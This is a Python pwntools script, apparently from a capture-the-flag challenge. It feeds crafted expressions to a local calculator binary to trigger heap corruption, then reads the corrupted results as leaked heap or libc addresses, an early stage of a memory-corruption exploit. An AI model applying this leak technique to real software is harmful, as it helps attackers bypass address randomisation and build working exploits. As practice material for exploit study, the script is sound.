#!/usr/bin/env python3
"""
Analyze corruption values to understand what we're leaking
"""
from pwn import *

context.log_level = 'error'

def to_unsigned(val, bits=128):
    if val < 0:
        return val + (1 << bits)
    return val

def analyze(desc, result, expected):
    print(f"\n{desc}")
    print(f"  Result: {result}")
    print(f"  Expected: {expected}")

    if result == expected:
        print(f"  Status: NO CORRUPTION")
        return

    # Convert to unsigned 128-bit
    result_u = to_unsigned(result, 128) if isinstance(result, int) else 0

    low = result_u & ((1 << 64) - 1)
    high = (result_u >> 64) & ((1 << 64) - 1)

    print(f"  Raw (unsigned): {hex(result_u)}")
    print(f"  Low 64: {hex(low)}")
    print(f"  High 64: {hex(high)}")

    # Check for heap-like values
    if 0x500000000 <= low <= 0x7fffffffffff and not (0x7f0000000000 <= low):
        heap_base = (low >> 12) << 12
        print(f"  Low looks like HEAP: base ~{hex(heap_base)}")

    if 0x7f0000000000 <= low <= 0x7fffffffffff:
        print(f"  Low looks like LIBC!")

    if 0x7f0000000000 <= high <= 0x7fffffffffff:
        print(f"  High looks like LIBC!")

def conn():
    return process('./calc/chall')

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode())
    line = p.recvline()
    if b'Result = ' in line:
        return int(line.split(b'Result = ')[1].strip().decode())
    return None

def main():
    print("="*60)
    print("Analyzing corruption patterns")
    print("="*60)

    # Test 1: Basic pattern
    p = conn()
    send_expr(p, "77777")
    r = send_expr(p, "1+2+77777")
    analyze("1+2+77777 (after adding 77777)", r, 77780)
    p.close()

    # Test 2: Different target values
    p = conn()
    send_expr(p, "3")
    r = send_expr(p, "1+2+3")
    analyze("1+2+3 (after adding 3)", r, 6)
    p.close()

    # Test 3: Larger numbers
    p = conn()
    send_expr(p, "99999")
    r = send_expr(p, "1+2+99999")
    analyze("1+2+99999 (after adding 99999)", r, 100002)
    p.close()

    # Test 4: Multiple entries to change heap state
    p = conn()
    for i in range(5):
        send_expr(p, str(10000 + i))
    r = send_expr(p, "1+2+10000")
    analyze("1+2+10000 (after 5 entries)", r, 10003)
    p.close()

    # Test 5: Many entries
    p = conn()
    for i in range(50):
        send_expr(p, str(10000 + i))
    r = send_expr(p, "1+2+10000")
    analyze("1+2+10000 (after 50 entries)", r, 10003)
    p.close()

    # Test 6: Very many entries (try to get unsorted bin)
    p = conn()
    for i in range(200):
        send_expr(p, str(10000 + i))
    r = send_expr(p, "1+2+10000")
    analyze("1+2+10000 (after 200 entries)", r, 10003)
    p.close()

    # Test 7: Multiplication pattern
    p = conn()
    send_expr(p, "7")
    r = send_expr(p, "2*3+7")
    analyze("2*3+7 (after adding 7)", r, 13)
    p.close()

    # Test 8: Subtraction pattern
    p = conn()
    send_expr(p, "5")
    r = send_expr(p, "10-3+5")
    analyze("10-3+5 (after adding 5)", r, 12)
    p.close()

    # Test 9: Test at exact capacity boundary
    print("\n" + "="*60)
    print("Testing capacity boundaries")
    print("="*60)

    for num_entries in [0, 1, 2, 3, 4, 7, 8, 15, 16, 31, 32]:
        p = conn()
        target = 50000 + num_entries
        send_expr(p, str(target))
        for i in range(num_entries):
            send_expr(p, str(10000 + i))
        r = send_expr(p, f"1+2+{target}")
        expected = 3 + target

        if r != expected:
            leaked = to_unsigned(r - 3, 128)
            low = leaked & ((1 << 64) - 1)
            high = (leaked >> 64) & ((1 << 64) - 1)
            is_libc = 0x7f0000000000 <= low <= 0x7fffffffffff
            print(f"  {num_entries} entries: CORRUPT Low={hex(low)[:20]} {'LIBC!' if is_libc else ''}")
        else:
            print(f"  {num_entries} entries: OK")
        p.close()

if __name__ == '__main__':
    main()
